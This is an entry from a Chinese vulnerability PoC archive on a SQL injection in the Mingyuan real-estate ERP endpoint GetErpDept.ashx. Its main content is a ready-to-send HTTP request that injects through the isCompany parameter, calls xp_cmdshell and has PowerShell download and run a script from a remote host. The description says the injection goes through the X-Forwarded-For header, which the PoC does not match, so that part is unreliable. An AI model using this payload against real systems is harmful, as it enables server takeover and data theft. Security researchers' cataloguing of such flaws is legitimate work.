---
title: 明源地产ERP系统 /XmjdUI/Handle/GetErpDept.ashx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,两高一弱2025
vendor: 明源云
product: 明源地产ERP系统
published: '2025-08-22'
poc: Public
language: http
source: https://gobysec.net/updates#Mingyuan
biupoc_url: https://poc.biu.life/ti/wyDK6pN5Gr-Qg9ReSPgkXQCpPyAUiCNUShfJ6CjMQVtW-8DyLIjKxcZ9oGMs0TaCJOiKpqh-92bU5IGFnuTdS_mSxzBIP4CpmeHPdpnokULUkUr4B4hEMWRv52hEieBk
references:
- https://cn-sec.com/archives/4429769.html
- https://www.bz0.cc/post/17.html
- https://www.ddpoc.com/DVB-2023-5280.html
- https://stack.chaitin.com/poc/detail/3472
- https://cn-sec.com/archives/5119295.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E5%9C%B0%E4%BA%A7ERP%E6%8E%A5%E5%8F%A3Service.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/o5p6q/article/details/153865479
---

# 明源地产ERP系统 /XmjdUI/Handle/GetErpDept.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wyDK6pN5Gr-Qg9ReSPgkXQCpPyAUiCNUShfJ6CjMQVtW-8DyLIjKxcZ9oGMs0TaCJOiKpqh-92bU5IGFnuTdS_mSxzBIP4CpmeHPdpnokULUkUr4B4hEMWRv52hEieBk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,两高一弱2025
- **影响产品**：明源地产ERP系统
- **收录日期**：2025-08-22
- **PoC 状态**：Public

## 描述

明源地产ERP是一款专为房地产行业设计的企业资源规划（ERP）系统，旨在帮助房地产企业实现全面的信息化管理，提高运营效率和管理水平。该漏洞存在于WebService服务中，攻击者可以通过在X-Forwarded-For头中注入恶意SQL语句，绕过IP权限校验，进而获取数据库中的敏感信息（如管理员密码、用户个人信息），甚至可能通过高权限操作获取服务器系统权限。

## PoC

```http
POST /XmjdUI/Handle/GetErpDept.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 130
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

isCompany=');exec master..xp_cmdshell "sqlps IEX ((new-object net.webclient).downloadstring('http://[REDACTED]/mXzHa'))"--
```

独立文件：[`pocs/2025/2025_明源地产erp系统-xmjdui-handle-geterpdept-ashx-sql-注入漏洞.http`](../../pocs/2025/2025_明源地产erp系统-xmjdui-handle-geterpdept-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Mingyuan
- https://cn-sec.com/archives/4429769.html
- https://www.bz0.cc/post/17.html
- https://www.ddpoc.com/DVB-2023-5280.html
- https://stack.chaitin.com/poc/detail/3472
- https://cn-sec.com/archives/5119295.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E5%9C%B0%E4%BA%A7ERP%E6%8E%A5%E5%8F%A3Service.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/o5p6q/article/details/153865479
